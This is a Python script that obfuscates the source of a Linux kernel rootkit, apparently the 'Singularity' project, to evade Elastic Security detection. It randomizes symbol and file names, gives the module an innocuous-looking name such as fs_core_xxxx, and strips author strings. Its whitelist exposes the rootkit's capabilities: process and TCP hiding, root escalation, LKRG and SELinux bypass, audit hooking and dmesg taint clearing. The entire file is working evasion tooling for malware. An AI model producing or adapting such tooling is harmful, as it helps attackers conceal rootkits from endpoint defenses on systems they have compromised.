#!/usr/bin/env python3
"""Source obfuscator — mirrors the author's published technique 1
("Evading Elastic Security": symbol randomization, file renames, string
escaping, fresh Makefile). Renames every project-local function, keeps a
protected-name whitelist of kernel APIs, and emits a randomized module name.

Usage: python3 obfuscator/name_randomizer.py --input . --output /var/lib/dkms/sg_build
"""
import argparse, os, random, re, shutil, string, sys

PROTECTED = {
    'int','void','long','char','bool','size_t','ssize_t','u8','u16','u32','u64',
    's8','s16','s32','s64','unsigned','static','const','struct','enum','union',
    'module_init','module_exit','THIS_MODULE','current','notrace','asmlinkage',
    'kmalloc','kzalloc','kvmalloc','kvfree','kfree','printk','pr_debug','pr_info',
    'copy_from_user','copy_to_user','fget','fput','kernel_write','filp_open',
    'filp_close','strncpy_from_user','snprintf','strlen','strstr','strcasestr',
    'strcmp','strncmp','memset','memcpy','container_of','rcu_read_lock',
    'rcu_read_unlock','pid_task','find_vpid','get_task_struct','put_task_struct',
    'schedule_work','INIT_WORK','kmalloc_array','spin_lock_irqsave',
    'spin_unlock_irqrestore','msleep','resolve_sym','add_hidden_pid',
    'add_child_pid','is_hidden_pid','is_child_pid','pid_is_thread',
    'hidden_pid_count','child_pid_count','should_hide_pid_by_int',
    
    'taskstats_user_cmd',
    'resolve_sym',

    # inter-module API
    'SpawnRoot','hide_process_tree','hide_parent_lineage',
    'sd_protect_symbol','sd_bootstrap_kprobe_hook','sd_register_hidden_task',
    'nch_seed_module_self',
    'sd_init_mod_pages','lkrg_bypass_init','lkrg_bypass_exit',
    'selfdefense_init','selfdefense_exit','reset_tainted_init',
    'reset_tainted_exit','hiding_open_init','hiding_open_exit',
    'become_root_init','become_root_exit','hiding_directory_init',
    'hiding_directory_exit','hiding_stat_init','hiding_stat_exit',
    'hiding_tcp_init','hiding_tcp_exit','clear_taint_dmesg_init',
    'clear_taint_dmesg_exit','hooks_write_init','hooks_write_exit',
    'hiding_chdir_init','hiding_chdir_exit','hiding_readlink_init',
    'hiding_readlink_exit','bpf_hook_init','bpf_hook_exit',
    'hiding_icmp_init','hiding_icmp_exit','trace_pid_init','trace_pid_cleanup',
    'hooking_audit_init','hooking_audit_exit','taskstats_hook_init',
    'taskstats_hook_exit','sysrq_hook_init','sysrq_hook_exit',
    'hiding_notify_init','hiding_notify_exit',
    'add_hidden_socket_inode','get_blocked_audit_count','get_total_audit_count',
    'module_hide_current_deferred','module_hide_cancel_deferred',
    'module_hide_current','filter_dirents','should_hide_name','should_hide_path',
    'is_hidden_pid_string','bypass_selinux_disable',
    'enable_umh_bypass','disable_umh_bypass',
    # macro-generated (token-paste) names — the regex sees the HOOK() table
    # references but not the ##N definitions, so renaming them breaks the build
    'orig_bpf_trace_run1','orig_bpf_trace_run2','orig_bpf_trace_run3',
    'orig_bpf_trace_run4','orig_bpf_trace_run5','orig_bpf_trace_run6',
    'orig_bpf_trace_run7','orig_bpf_trace_run8','orig_bpf_trace_run9',
    'orig_bpf_trace_run10','orig_bpf_trace_run11','orig_bpf_trace_run12',
    'hook_bpf_trace_run1','hook_bpf_trace_run2','hook_bpf_trace_run3',
    'hook_bpf_trace_run4','hook_bpf_trace_run5','hook_bpf_trace_run6',
    'hook_bpf_trace_run7','hook_bpf_trace_run8','hook_bpf_trace_run9',
    'hook_bpf_trace_run10','hook_bpf_trace_run11','hook_bpf_trace_run12',
    'hook_trace_call_bpf','hook_bpf_ia32','orig_bpf_ia32',
}

FUNC_PATTERNS = [
    re.compile(r'\bnotrace\s+(?:static\s+)?(?:int|void|long|bool|ssize_t|asmlinkage)\s+(\w+)\s*\('),
    re.compile(r'\bstatic\s+(?:notrace\s+)?(?:int|void|long|bool|ssize_t|asmlinkage)\s+(\w+)\s*\('),
    re.compile(r'\bstatic\s+asmlinkage\s+\w+\s+(\w+)\s*\('),
    re.compile(r'\bnotrace\s+static\s+asmlinkage\s+\w+\s+(\w+)\s*\('),
    re.compile(r'\b(\w+_init)\s*\(\s*void\s*\)'),
    re.compile(r'\b(\w+_exit)\s*\(\s*void\s*\)'),
]

VAR_PATTERNS = [
    re.compile(r'\(\s*\*?\s*(orig_\w+)\s*\)?\s*\('),
    re.compile(r'\b(orig_\w+)\s*\)\s*\('),
    re.compile(r'\bbool\s+(needs_\w+)\s*;'),
]

EXTRA_RENAME = [
    'singularity', 'Singularity', 'MatheuZSecurity',
    'kcompactd0', 'obliviate', 'matheuz', 'jira',
    'Rootkit Researchers',
]

def rand_name(rng):
    p = rng.choice(['sys','kern','dev','mm','fs','net','proc','sched','block'])
    s = rng.choice(['handler','helper','worker','ops','func','entry','cb'])
    m = ''.join(rng.choices(string.ascii_lowercase, k=rng.randint(3,6)))
    return f"{p}_{m}_{s}"

def collect_names(src_files):
    names = set()
    for path in src_files:
        text = open(path).read()
        for pat in FUNC_PATTERNS + VAR_PATTERNS:
            names.update(m.group(1) for m in pat.finditer(text))
    names.update(EXTRA_RENAME)
    return sorted(n for n in names if n not in PROTECTED and not n.startswith('__'))

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--input', required=True)
    ap.add_argument('--output', required=True)
    ap.add_argument('--seed', type=int, default=None)
    args = ap.parse_args()
    rng = random.Random(args.seed)

    src = os.path.abspath(args.input)
    dst = os.path.abspath(args.output)
    if os.path.exists(dst):
        shutil.rmtree(dst)
    shutil.copytree(src, dst, ignore=shutil.ignore_patterns('.git','obfuscator','fragments'))

    c_files = []
    for root, _, files in os.walk(dst):
        for f in files:
            if f.endswith(('.c','.h')):
                c_files.append(os.path.join(root, f))

    names = collect_names(c_files)
    # Identifiers referenced inside #define bodies are never renamed: the
    # define text is preserved verbatim (a renamed macro parameter breaks
    # token pasting; a renamed real identifier desyncs from its
    # definition), so any occurrence inside a define could not be updated.
    # Macro parameters (nm/reg/...) fall out naturally: they are pasted,
    # not renamed.
    protected_ids = set()
    for path in c_files:
        cont = False
        for ln in open(path).read().splitlines():
            is_def = cont or ln.lstrip().startswith('#define')
            if is_def:
                protected_ids.update(re.findall(r'\b\w+\b', ln))
            cont = is_def and ln.rstrip().endswith('\\')
    names = [n for n in names if n not in protected_ids]
    mapping = {n: rand_name(rng) for n in names}

    # module name + file renames
    mod_name = f"{rng.choice(['fs','net','blk','drv'])}_core_" + ''.join(rng.choices(string.ascii_lowercase, k=4))

    for path in c_files:
        raw = open(path).read()
        # Keep the generator-macro definitions (and their continuation
        # lines) verbatim: their `nm` is a macro parameter.
        parts = []
        cont = False
        for ln in raw.splitlines(True):
            stripped = ln.lstrip()
            # Protect every #define (and continuation) from the rename:
            # a macro body mixes parameters with real identifiers, and a
            # renamed parameter breaks token pasting while a renamed real
            # identifier desyncs from its definition. Identifiers used in
            # define bodies are excluded from the mapping instead.
            is_def = cont or stripped.startswith('#define')
            parts.append(('define' if is_def else 'code', ln))
            cont = is_def and ln.rstrip('\n').endswith('\\')
        def rename_code(code):
            for old in sorted(mapping, key=len, reverse=True):
                code = re.sub(r'\b' + re.escape(old) + r'\b', mapping[old], code)
            return code
        out, buf = [], []
        def flush():
            if buf:
                out.append(rename_code(''.join(buf)))
                del buf[:]
        for kind, ln in parts:
            if kind == 'define':
                flush()
                out.append(ln)
            else:
                buf.append(ln)
        flush()
        open(path, 'w').write(''.join(out))
    # rename source files themselves
    for root, _, files in os.walk(dst):
        for f in files:
            if f.endswith(('.c','.h')) and f != 'core.h':
                base = os.path.splitext(f)[0]
                if base in mapping:
                    os.rename(os.path.join(root, f),
                              os.path.join(root, mapping[base] + os.path.splitext(f)[1]))

    # rewrite Makefile with new module name and object list
    mk = os.path.join(dst, 'Makefile')
    if os.path.exists(mk):
        text = open(mk).read()
        # The build keys off MODULE_NAME; only renaming the legacy obj-m
        # literal left the fresh kernel module named net_core_helper.
        text = re.sub(r'^MODULE_NAME\s*[?:+]?=\s*\S+',
                      f'MODULE_NAME := {mod_name}', text, flags=re.M)
        if 'MODULE_NAME :=' not in text:
            text = f'MODULE_NAME := {mod_name}\n' + text
        text = text.replace('obj-m += singularity.o', f'obj-m += $(MODULE_NAME).o')
        text = re.sub(r'singularity-objs', '$(MODULE_NAME)-objs', text)
        open(mk, 'w').write(text)

    print(f"[+] module name: {mod_name}")
    print(f"[+] renamed {len(mapping)} symbols")
    print(f"[+] output: {dst}")

if __name__ == '__main__':
    main()
